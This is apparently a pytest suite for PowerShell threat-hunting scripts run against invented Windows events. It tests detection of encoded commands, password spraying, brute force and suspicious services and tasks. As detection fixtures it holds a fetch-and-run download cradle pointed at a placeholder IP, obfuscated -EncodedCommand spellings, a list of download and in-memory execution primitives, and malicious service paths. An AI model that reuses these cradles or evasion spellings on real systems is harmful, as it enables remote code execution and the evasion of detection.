"""The PowerShell hunts, run for real on invented events.

Needs PowerShell. Set TRIAGE_PWSH to choose which one (CI does: pwsh on Linux,
pwsh and powershell, version 5.1, on Windows) and a missing binary then fails
instead of skipping.
"""

import json
import os
import shutil
import subprocess
import sys
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))
sys.path.insert(0, str(ROOT / "samples"))

import make_windows_events as sample  # noqa: E402
from make_windows_events import encoded, event, logon, process, task  # noqa: E402

from triage.correlator import Correlator  # noqa: E402
from triage.parsers import load  # noqa: E402
from triage.scorer import score_all  # noqa: E402

HUNT = ROOT / "hunt"
PWSH = shutil.which(os.environ.get("TRIAGE_PWSH", "pwsh"))
needs_pwsh = pytest.mark.skipif(PWSH is None and "TRIAGE_PWSH" not in os.environ,
                                reason="PowerShell is not installed")

HOST = "srv-01"
CMD = r"C:\Windows\System32\cmd.exe"
DOWNLOAD = "Invoke-RestMethod http://203.0.113.50/a.txt | Invoke-Expression"
SYSMON = sample.SYSMON


def powershell(*arguments):
    return subprocess.run([PWSH, "-NoProfile", "-ExecutionPolicy", "Bypass", *map(str, arguments)],
                          capture_output=True, text=True, errors="replace", timeout=120)


def run_hunt(tmp_path, events, *options):
    source, out = tmp_path / "events.json", tmp_path / "alerts.json"
    source.write_text(json.dumps(events), encoding="utf-8")
    done = powershell("-File", HUNT / "Invoke-WindowsHunt.ps1", "-Path", source, "-OutFile", out, *options)
    assert done.returncode == 0, done.stdout + done.stderr
    return json.loads(out.read_text(encoding="utf-8"))


def by_host(alerts):
    found = {}
    for a in alerts:
        found.setdefault(a["host"], []).append(a)
    return found


def test_the_scripts_are_ascii():
    # Windows PowerShell 5.1 reads a file without a BOM in the local code page.
    for script in HUNT.glob("*.ps1"):
        script.read_bytes().decode("ascii")


def test_the_sample_is_what_its_script_writes():
    assert (ROOT / "samples" / "windows.json").read_text(encoding="utf-8") == sample.render()


@needs_pwsh
def test_the_sample_becomes_one_critical_and_one_medium(tmp_path):
    alerts = run_hunt(tmp_path, sample.build())
    assert [(a["host"][:6], a["technique_id"], a["severity"]) for a in alerts] == [
        ("ws-14.", "T1059", "medium"),
        ("web-01", "T1078", "critical"),
        ("web-01", "T1110", "medium"),
        ("web-01", "T1059", "high"),
        ("web-01", "T1543", "high"),
        ("web-01", "T1070", "high"),
    ]
    incidents = Correlator(window_minutes=30).correlate(load(str(tmp_path / "alerts.json")))
    score_all(incidents)
    assert sorted((i.host, i.severity.name) for i in incidents) == [
        ("web-01.corp.example", "CRITICAL"), ("ws-14.corp.example", "MEDIUM")]


@needs_pwsh
def test_no_events_is_an_empty_list(tmp_path):
    assert run_hunt(tmp_path, []) == []


@needs_pwsh
def test_one_alert_is_still_a_list(tmp_path):
    alerts = run_hunt(tmp_path, [event(0, HOST, "Security", 1102, SubjectUserName="bob")])
    assert [(a["technique_id"], a["raw"]) for a in alerts] == [("T1070", "account: bob")]


# --- encoded commands ------------------------------------------------------

SPELLINGS = {
    "full": "powershell.exe -EncodedCommand {}",
    "short": "powershell.exe -e {}",
    "ec": "powershell.exe -ec {}",
    "case": "powershell.exe -NoP -eNcOdEd {}",
    "slash": "powershell.exe /enc {}",
    "en-dash": "powershell.exe \u2013enc {}",
    "two-dashes": "powershell.exe --enc {}",
    "quoted": 'powershell.exe -enc "{}"',
    "quoted-name": 'powershell.exe "-enc" {}',
    "quoted-letter": 'powershell.exe -e"n"c {}',
    "inside-cmd": 'cmd.exe /c "powershell -enc {}"',
    "renamed": r"C:\Users\Public\notes.exe -enc {}",
}


@needs_pwsh
def test_spellings_powershell_accepts_are_decoded(tmp_path):
    events = [process(i, name, line.format(encoded(DOWNLOAD)), CMD)
              for i, (name, line) in enumerate(SPELLINGS.items())]
    found = by_host(run_hunt(tmp_path, events))
    assert set(found) == set(SPELLINGS)
    for name, alerts in found.items():
        assert [a["severity"] for a in alerts] == ["high"], name
        assert DOWNLOAD in alerts[0]["raw"], name


@needs_pwsh
def test_padding_does_not_hide_an_encoded_command(tmp_path):
    code = encoded(DOWNLOAD)
    russian = DOWNLOAD + " #" + "\u0436" * 200
    events = [process(0, "space", f'powershell -enc "{code[:8]} {code[8:]}"', CMD),
              process(1, "other-alphabet", "powershell -enc " + encoded(russian), CMD),
              process(2, "short", "powershell -enc " + encoded("iex"), CMD)]
    assert {a["host"]: a["severity"] for a in run_hunt(tmp_path, events)} == {
        "space": "high", "other-alphabet": "high", "short": "high"}


@needs_pwsh
def test_what_is_not_an_encoded_command_stays_quiet(tmp_path):
    lines = {
        "plain": "powershell.exe -NoProfile -File C:\\scripts\\backup.ps1",
        "other-flag": "tool.exe -key " + encoded(DOWNLOAD),
        "not-text": "tool.exe -enc " + "/" * 40,
        "colon": "powershell.exe -enc:" + encoded(DOWNLOAD),   # PowerShell refuses this one
        "three-dashes": "powershell.exe ---enc " + encoded(DOWNLOAD),   # and this one
        "policy": "powershell.exe -ExecutionPolicy Bypass -Command Get-Date",
        "odd-length": "tool.exe -e abcdefghijklmnopqrstuvwxyz",
    }
    events = [process(i, name, line, CMD) for i, (name, line) in enumerate(lines.items())]
    assert run_hunt(tmp_path, events) == []


MORE_CODE = [
    "iex $a", "Invoke-Expression $a", "$w.DownloadString('u')", "$w.DownloadFile('u', 'f')", "$w.DownloadData('u')",
    "New-Object Net.WebClient", "New-Object Net.Http.HttpClient", "New-Object Net.Sockets.TCPClient",
    "Invoke-WebRequest u", "iwr u", "wget u -OutFile a.exe", "curl u -o a.exe", "Invoke-RestMethod u", "irm u",
    "Start-BitsTransfer u", "bitsadmin /transfer j u f", "certutil -urlcache -f u f", "[Convert]::FromBase64String($a)",
    "[scriptblock]::Create($a)", "$k::VirtualAlloc(0)", "[Reflection.Assembly]::Load($a)", "Add-Type $a", "i`ex $a",
]
SERVERS = ["w3wp.exe", "httpd.exe", "apache.exe", "nginx.exe", "php-cgi.exe", "tomcat9.exe", "sqlservr.exe",
           "WINWORD.EXE", "EXCEL.EXE", "POWERPNT.EXE", "OUTLOOK.EXE", "MSACCESS.EXE", "ONENOTE.EXE"]


@needs_pwsh
def test_the_severity_follows_the_text_and_the_parent(tmp_path):
    def run(host, text, parent):
        return process(0, host, "powershell -enc " + encoded(text), "C:\\x\\" + parent)

    events = [run(f"text-{i}", text, "cmd.exe") for i, text in enumerate(MORE_CODE)]
    events += [run(f"server-{p}".lower(), "whoami /all", p) for p in SERVERS]
    events += [run("inventory", "Get-Service", "cmd.exe"), run("java", "Get-Date", "java.exe"),
               run("not-a-server", "whoami /all", "excel.exe.example.exe")]
    events.append(event(4, "sysmon", SYSMON, 1, CommandLine="powershell -enc " + encoded("whoami /all"),
                        ParentImage=r"C:\inetpub\w3wp.exe"))
    got = {a["host"]: a["severity"] for a in run_hunt(tmp_path, events)}
    expected = {f"text-{i}": "high" for i in range(len(MORE_CODE))}
    expected.update({f"server-{p}".lower(): "critical" for p in SERVERS})
    expected.update({"inventory": "medium", "java": "high", "not-a-server": "medium", "sysmon": "critical"})
    assert got == expected


@needs_pwsh
def test_one_process_logged_twice_is_one_alert(tmp_path):
    line = "powershell -enc " + encoded(DOWNLOAD)

    def sysmon(minutes, host):
        return event(minutes, host, SYSMON, 1, CommandLine=line, ParentImage=CMD)

    events = [
        process(0, "both-logs", line, CMD), sysmon(0.01, "both-logs"),
        # Older versions of Windows do not log the parent in 4688.
        process(0, "worse", line, ""),
        event(0.01, "worse", SYSMON, 1, CommandLine=line, ParentImage=r"C:\x\w3wp.exe"),
        process(0, "through-cmd", f'cmd /c "{line}"', CMD), process(0.01, "through-cmd", line, CMD),
        process(0, "later", line, CMD), sysmon(0.05, "later"),   # three seconds
        process(0, "other-text", line, CMD), process(0.01, "other-text", "powershell -enc " + encoded("iex 1"), CMD),
    ]
    found = by_host(run_hunt(tmp_path, events))
    assert {h: len(a) for h, a in found.items()} == {"both-logs": 1, "through-cmd": 1, "later": 2, "other-text": 2, "worse": 2}
    assert [a["severity"] for a in found["worse"]] == ["high", "critical"]


@needs_pwsh
def test_an_id_from_another_log_is_ignored(tmp_path):
    line = "powershell -enc " + encoded(DOWNLOAD)
    events = [event(0, HOST, "System", 1, CommandLine=line), event(1, HOST, "Application", 1102),
              event(2, HOST, "Application", 7045, ServiceName="x", ImagePath=r"C:\Users\Public\x.exe"),
              event(3, HOST, "System", 4688, CommandLine=line)]
    events += [dict(e, Log="Application") for e in failures(HOST, ["admin"] * 20)]
    assert run_hunt(tmp_path, events) == []


# --- password attacks ------------------------------------------------------

def failures(host, users, ip="198.51.100.7", every=0.1, start=0.0):
    return [logon(start + i * every, host, u, ip, ok=False) for i, u in enumerate(users)]


@needs_pwsh
def test_spray_and_brute_force_thresholds(tmp_path):
    many = [f"user{i}" for i in range(8)]
    events = [
        *failures("spray", many),
        *failures("seven", many[:7]),
        *failures("brute", ["admin"] * 10),
        *failures("nine", ["admin"] * 9),
        *failures("slow-brute", ["admin"] * 30, every=2),
        # Names a PowerShell hashtable would confuse with its own properties.
        *failures("named-count", ["count", "keys", "values", *many[:5]]),
        *failures("slow", many, every=3),
        *failures("one-account-many-cases", ["Admin", "ADMIN"] * 4),
        *failures("local", ["admin"] * 20, ip="127.0.0.1"),
        *failures("no-address", ["admin"] * 20, ip="-"),
        *[e for i, u in enumerate(many) for e in failures("many-sources", [u], ip=f"198.51.100.{i}")],
    ]
    alerts = run_hunt(tmp_path, events)
    assert {a["host"]: a["signature"] for a in alerts} == {
        "spray": "Password spray", "named-count": "Password spray", "brute": "Password brute force"}
    assert len(alerts) == 3
    assert {a["severity"] for a in alerts} == {"medium"}


@needs_pwsh
def test_a_long_attack_raises_one_alert_per_window(tmp_path):
    alerts = run_hunt(tmp_path, failures(HOST, ["admin"] * 250, every=0.1))   # 25 minutes
    assert len(alerts) == 3


MANY = [f"user{i}" for i in range(8)]
ATTACKER = "198.51.100.7"


def logon_alerts(alerts):
    return {a["host"]: (a["severity"], a["src_ip"]) for a in alerts if a["technique_id"] == "T1078"}


@needs_pwsh
def test_success_on_an_account_that_failed(tmp_path):
    def ok(minutes, host, user, ip=ATTACKER):
        return logon(minutes, host, user, ip, ok=True)

    events = [
        *failures("cracked", MANY), ok(2, "cracked", "USER3"), ok(3, "cracked", "user3"),
        *failures("brute", ["admin"] * 10), ok(40, "brute", "admin"),
        # The spray goes on after the alert; the account that gives in came later.
        *failures("late-target", MANY + ["user8", "user9"]), ok(50, "late-target", "user9"),
        *failures("ipv6-form", MANY, ip="::ffff:" + ATTACKER), ok(2, "ipv6-form", "user3"),
        # A failure keeps the name as typed, a success has the short one.
        *failures("upn", ["admin@corp.example"] * 10), ok(40, "upn", "admin"),
        *failures("domain", ["CORP\\admin"] * 10), ok(40, "domain", "admin"),
        # The attack goes on for two hours; the hour counts from its last alert.
        *failures("long", ["admin"] * 120, every=1), ok(150, "long", "admin"),
        *failures("edge-in", ["admin"] * 10), ok(60, "edge-in", "admin"),
        *failures("odd-names", ["count", "keys", *MANY]), ok(40, "odd-names", "user1"),

        *failures("edge-out", ["admin"] * 10), ok(62, "edge-out", "admin"),
        *failures("other-address", MANY), ok(2, "other-address", "user3", "10.0.0.4"),
        *failures("brute-other-account", ["admin"] * 10), ok(2, "brute-other-account", "helpdesk"),
        *failures("typo", ["user3"] * 2), ok(2, "typo", "user3"),
    ]
    alerts = run_hunt(tmp_path, events)
    raised = ["cracked", "brute", "late-target", "ipv6-form", "upn", "domain", "long", "edge-in", "odd-names"]
    assert logon_alerts(alerts) == {h: ("critical", ATTACKER) for h in raised}
    assert sum(a["technique_id"] == "T1078" for a in alerts) == len(raised)   # once per account


@needs_pwsh
def test_a_spray_that_guesses_right_the_first_time(tmp_path):
    """The account with the right password never fails."""
    def spray(host, right, start=0.0):
        return [logon(start + i * 0.5, host, f"user{i}", ATTACKER, ok=(i == right)) for i in range(16)]

    def ok(minutes, host, user):
        return logon(minutes, host, user, ATTACKER, ok=True)

    events = [
        *spray("before-threshold", 3), *spray("after-threshold", 14), *spray("first-guess", 0),
        *failures("brute-then-spray", ["admin"] * 12), *spray("brute-then-spray", 3, start=2),
        *failures("soon-after", MANY), ok(5, "soon-after", "helpdesk"),
        *failures("much-later", MANY), ok(30, "much-later", "helpdesk"),
        *failures("machine", MANY), ok(1, "machine", "SRV-01$"), ok(1, "machine", "ANONYMOUS LOGON"),
        # A shared address: this account logged on from it before.
        ok(0, "known", "user3"), *spray("known", 3, start=30),
        ok(0, "known-recent", "user3"), *spray("known-recent", 3, start=1),
    ]
    assert logon_alerts(run_hunt(tmp_path, events)) == {
        "before-threshold": ("critical", ATTACKER), "after-threshold": ("critical", ATTACKER),
        "soon-after": ("critical", ATTACKER), "brute-then-spray": ("critical", ATTACKER),
        # Nothing tells the first guess from an ordinary logon, except the spray.
        "first-guess": ("high", ATTACKER),
        "known": ("high", ATTACKER), "known-recent": ("high", ATTACKER)}


@needs_pwsh
def test_two_attacks_hours_apart_are_two_attacks(tmp_path):
    events = [
        *failures("again", MANY), logon(2, "again", "user3", ATTACKER, ok=True),
        *failures("again", MANY, start=300), logon(302, "again", "user3", ATTACKER, ok=True),
        *failures("others", MANY), *failures("others", ["admin"] * 10, start=300),
        logon(320, "others", "user3", ATTACKER, ok=True),
        *failures("typo-next-day", MANY), *failures("typo-next-day", ["user3"], start=600),
        logon(601, "typo-next-day", "user3", ATTACKER, ok=True),
        # A logon, then a program that keeps an old password.
        logon(1, "logon-first", "admin", ATTACKER, ok=True), *failures("logon-first", ["admin"] * 10, start=5),
        # The spray is over; only the brute force on one account goes on.
        *failures("spray-over", MANY), *failures("spray-over", ["admin"] * 10, start=15),
        logon(17, "spray-over", "helpdesk", ATTACKER, ok=True),
    ]
    alerts = run_hunt(tmp_path, events)
    assert [(a["host"], a["severity"]) for a in alerts if a["technique_id"] == "T1078"] == [
        ("again", "critical"), ("again", "critical")]   # a cracked account does not become a known one
    assert sum(a["technique_id"] == "T1110" for a in alerts) == 8


@needs_pwsh
def test_the_thresholds_are_parameters(tmp_path):
    events = [*failures("spray3", MANY[:3], every=2), *failures("brute4", ["admin"] * 4),
              logon(20, "brute4", "admin", ATTACKER, ok=True)]
    assert run_hunt(tmp_path, events) == []
    alerts = run_hunt(tmp_path, events, "-SprayAccounts", "3", "-BruteFailures", "4", "-WindowMinutes", "5")
    assert [(a["host"], a["technique_id"]) for a in alerts] == [
        ("brute4", "T1110"), ("spray3", "T1110"), ("brute4", "T1078")]
    alerts = run_hunt(tmp_path, events, "-SprayAccounts", "3", "-BruteFailures", "4", "-WindowMinutes", "3",
                      "-SuccessWithinMinutes", "15")
    assert [(a["host"], a["technique_id"]) for a in alerts] == [("brute4", "T1110")]


@needs_pwsh
def test_the_order_and_the_time_zone_of_the_input_do_not_matter(tmp_path):
    events = [*failures(HOST, MANY), logon(2, HOST, "user3", ATTACKER, ok=True)]
    expected = run_hunt(tmp_path, events)
    assert len(expected) == 2
    assert run_hunt(tmp_path, events[::-1]) == expected
    moved = [dict(e, TimeCreated=e["TimeCreated"].replace("T01:", "T05:").replace("Z", "+04:00")) for e in events]
    assert run_hunt(tmp_path, moved) == expected


# --- persistence -----------------------------------------------------------

ODD_SERVICES = {
    "encoded": "helper.exe -enc " + encoded("whoami /all"),
    "public": r"C:\Users\Public\helper.exe",
    "programdata": r'"C:\ProgramData\helper.exe" -k',
    "forward-slashes": "C:/Users/Public/helper.exe",
    "short-name": r"C:\PROGRA~3\helper.exe",
    "new-folder": r"C:\x\helper.exe",
    "other-drive": r"D:\helper.exe",
    "windows-root": r"%SystemRoot%\PSEXESVC.exe",
    "windows-temp": r"C:\Windows\Temp\helper.exe",
    "windows-tasks": r"C:\Windows\Tasks\helper.exe",
    "tracing": r"C:\Windows\tracing\helper.exe", "debug": r"C:\Windows\debug\helper.exe",
    "system-tasks": r"C:\Windows\System32\Tasks\helper.exe",
    "spool": r"C:\Windows\System32\spool\drivers\color\helper.exe",
    "var-programdata": r"%ProgramData%\helper.exe",
    "var-allusers": r"%ALLUSERSPROFILE%\helper.exe",
    "var-profile": r"%USERPROFILE%\Downloads\helper.exe",
    "var-temp": r"%TEMP%\helper.exe",
    "share": r"\\203.0.113.5\s\helper.exe",
    "admin-share": r"\\127.0.0.1\ADMIN$\a1b2.exe",
    "long-share": r"\\?\UNC\203.0.113.5\s\helper.exe",
    "defender-lookalike": r"C:\Users\Public\ProgramData\Microsoft\Windows Defender\helper.exe",
    "defender-dots": r"C:\ProgramData\Microsoft\Windows Defender\..\..\helper.exe",
    "systemroot-temp": r"\SystemRoot\Temp\helper.sys",
    "relative-dots": r"system32\..\..\Users\Public\helper.sys",
    "comspec": r"%COMSPEC% /c start helper",
    "cmd-no-space": "cmd.exe/c helper",
    "powershell": "powershell -File helper.ps1",
    "pwsh": r'"C:\Program Files\PowerShell\7\pwsh.exe" -File helper.ps1',
    "wscript": "wscript.exe helper.vbs", "cscript": "cscript.exe helper.vbs", "mshta": "mshta.exe helper.hta",
    "rundll32": r"C:\Windows\System32\rundll32.exe helper.dll,Run",
    "regsvr32": "regsvr32.exe /s helper.dll", "msiexec": "msiexec /q /i http://203.0.113.5/a.msi",
    "installutil": r"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe helper.dll",
}
ORDINARY_SERVICES = {
    "vendor": r'"C:\Program Files\Example\agent.exe" --service',
    "vendor-x86": r'"C:\Program Files (x86)\Example\agent.exe"',
    "unquoted": r"C:\Program Files\Example App\agent.exe -log C:\ProgramData\Example\a.log",
    "var-1": r"%ProgramFiles%\Example\agent.exe", "var-2": r"%ProgramW6432%\Example\agent.exe",
    "var-3": r"%ProgramFiles(x86)%\Example\agent.exe", "var-4": r"%CommonProgramFiles%\Example\agent.exe",
    "var-5": r"%CommonProgramFiles(x86)%\Example\agent.exe", "var-6": r"%windir%\System32\example.exe",
    "var-7": r"%SystemDrive%\Windows\System32\example.exe", "short-1": r"C:\PROGRA~1\Example\agent.exe",
    "short-2": r"C:\PROGRA~2\Example\agent.exe",
    "argument-named-cmd": r'"C:\Program Files\Example\agent.exe" --mode cmd',
    "vendor-d": r"D:\Program Files\Example\agent.exe",
    "explorer": r"C:\Windows\explorer.exe /NOUACCHECK",
    "svchost": r"%SystemRoot%\System32\svchost.exe -k netsvcs -p",
    "driver": r"\SystemRoot\System32\drivers\example.sys",
    "driver-relative": r"system32\drivers\example.sys",
    "driver-device": r"\??\C:\Windows\System32\drivers\example.sys",
    "defender": r'"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18\MsMpEng.exe"',
    "defender-driver": r"\??\C:\ProgramData\Microsoft\Windows Defender\Definition Updates\{0}\MpKslDrv.sys",
}


@needs_pwsh
def test_services(tmp_path):
    events = [event(0, h, "System", 7045, ServiceName="s", ImagePath=p)
              for h, p in {**ODD_SERVICES, **ORDINARY_SERVICES}.items()]
    alerts = run_hunt(tmp_path, events)
    assert sorted(a["host"] for a in alerts) == sorted(ODD_SERVICES)
    assert {(a["technique_id"], a["severity"]) for a in alerts} == {("T1543", "high")}
    why = {a["host"]: a["signature"] for a in alerts}
    assert why["comspec"] == why["powershell"] == "New service starts a script interpreter"
    assert why["share"] == why["long-share"] == "New service runs from a network share"
    assert why["defender-dots"] == why["var-temp"] == "New service runs from an unusual folder"


@needs_pwsh
def test_scheduled_tasks(tmp_path):
    tasks = {
        "shell": ("powershell.exe", "-File C:\\scripts\\x.ps1"),
        "profile": (r"%LOCALAPPDATA%\x.exe", ""),
        "escaped": ("cmd.exe", "/c a &amp;&amp; b"),
        "ordinary": (r"C:\Program Files\Example\update.exe", "/silent"),
    }
    events = [task(i, h, r"\t", c, a) for i, (h, (c, a)) in enumerate(tasks.items())]
    for name, program, folder in [("bare-in-public", "helper.exe", r"C:\Users\Public"),
                                  ("bare-in-vendor", "helper.exe", r"C:\Program Files\Example")]:
        events.append(event(8, name, "Security", 4698, TaskName="t", TaskContent=(
            f"<Exec><Command>{program}</Command><WorkingDirectory>{folder}</WorkingDirectory></Exec>")))
    ordinary = r"<Exec><Command>C:\Program Files\a.exe</Command></Exec>"
    events.append(event(9, "second-action", "Security", 4698, TaskName="t", TaskContent=(
        f"<Task><Actions>{ordinary}<Exec id='2'><Arguments>/c x</Arguments><Command>cmd</Command></Exec>"
        "<Exec><Command>cmd</Command></Exec></Actions></Task>")))
    alerts = run_hunt(tmp_path, events)
    assert {a["technique_id"] for a in alerts} == {"T1053"}
    raw = {a["host"]: a["raw"] for a in alerts}
    assert len(alerts) == len(raw)   # one alert per task
    assert raw == {
        "shell": r"task: \t; command: powershell.exe -File C:\scripts\x.ps1",
        "profile": r"task: \t; command: %LOCALAPPDATA%\x.exe",
        "escaped": r"task: \t; command: cmd.exe /c a && b",
        "bare-in-public": r"task: t; command: C:\Users\Public\helper.exe",
        "second-action": "task: t; command: cmd /c x"}


# --- robustness ------------------------------------------------------------

@needs_pwsh
@pytest.mark.parametrize("culture", ["fi-FI", "th-TH", "ar-SA"])
def test_the_regional_settings_do_not_change_the_dates(tmp_path, culture):
    """Finnish separates hours with a dot, Thailand counts years from another epoch."""
    source, out = tmp_path / "e.json", tmp_path / "a.json"
    source.write_text(json.dumps([event(0, HOST, "Security", 1102)]), encoding="utf-8")
    done = powershell("-Command", (
        f"[Threading.Thread]::CurrentThread.CurrentCulture = '{culture}'; "
        f"& '{HUNT / 'Invoke-WindowsHunt.ps1'}' -Path '{source}' -OutFile '{out}'"))
    assert done.returncode == 0, done.stderr
    assert json.loads(out.read_text(encoding="utf-8"))[0]["timestamp"] == "2026-06-13T01:00:00"


@needs_pwsh
def test_an_event_without_fields_does_not_stop_the_hunt(tmp_path):
    events = [dict(event(0, HOST, "Security", i), Data=None) for i in (4624, 4625, 4688, 4698)]
    events += [dict(event(0, HOST, "System", 7045), Data=None), event(1, HOST, "Security", 1102)]
    assert [a["technique_id"] for a in run_hunt(tmp_path, events)] == ["T1070"]


EXPORT = r"""
[Threading.Thread]::CurrentThread.CurrentCulture = 'th-TH'
function New-Fake($Log, $Id, $Body) {
    $e = [pscustomobject]@{ TimeCreated = [DateTime]::SpecifyKind([DateTime]::new(2026, 6, 13, 1, 0, $Id % 60), 'Utc'); MachineName = 'srv'
        LogName = $Log; Id = $Id; Xml = "<Event xmlns='urn:x'>$Body</Event>" }
    $e | Add-Member -PassThru ScriptMethod ToXml { $this.Xml }
}
function Get-WinEvent($FilterHashtable) {
    if ($FilterHashtable.LogName -ne 'Security') { throw 'no such log' }
    if ($env:DENIED) { throw 'access denied' }
    $data = '<EventData><Data Name="CommandLine">{0}</Data></EventData>'
    New-Fake Security 4688 ($data -f ('raw' + [char]1 + ' ref&#x1; &#31; tab&#9;&lt;end'))
    New-Fake Security 4698 '<EventData><broken></EventData>'
    New-Fake Security 1102 '<UserData><LogFileCleared><SubjectUserName>bob</SubjectUserName></LogFileCleared></UserData>'
}
& 'SCRIPT' -OutFile 'OUT'
exit $LASTEXITCODE
"""


@needs_pwsh
def test_the_export_keeps_what_it_can_read(tmp_path, monkeypatch):
    """Get-WinEvent only exists on Windows, so it is replaced by invented events."""
    out, script = tmp_path / "out.json", tmp_path / "export.ps1"
    text = EXPORT.replace("SCRIPT", str(HUNT / "Export-WindowsEvents.ps1")).replace("OUT", str(out))
    script.write_text(text, encoding="ascii")
    done = powershell("-File", script)
    events = {e["Id"]: e for e in json.loads(out.read_text(encoding="utf-8"))}
    assert events[4688]["Data"] == {"CommandLine": "raw? ref? ? tab\t<end"}
    assert events[4698]["Data"] == {}
    assert events[1102]["Data"] == {"SubjectUserName": "bob"}
    assert events[1102]["TimeCreated"] == "2026-06-13T01:00:22.000000Z"
    assert "1 events were exported without their fields" in done.stdout + done.stderr
    assert done.returncode == 0   # Sysmon and System were missing, Security was read

    monkeypatch.setenv("DENIED", "1")
    assert powershell("-File", script).returncode == 2


@needs_pwsh
def test_decoded_text_is_data(tmp_path):
    """The hunt never runs what it decodes, and a long command is cut."""
    trace = tmp_path / "ran.txt"
    text = f"Set-Content -Path '{trace}' -Value ran; " + "# pad " * 400
    alerts = run_hunt(tmp_path, [process(0, HOST, "powershell -enc " + encoded(text), CMD)])
    assert len(alerts) == 1 and len(alerts[0]["raw"]) <= 1003
    assert not trace.exists()
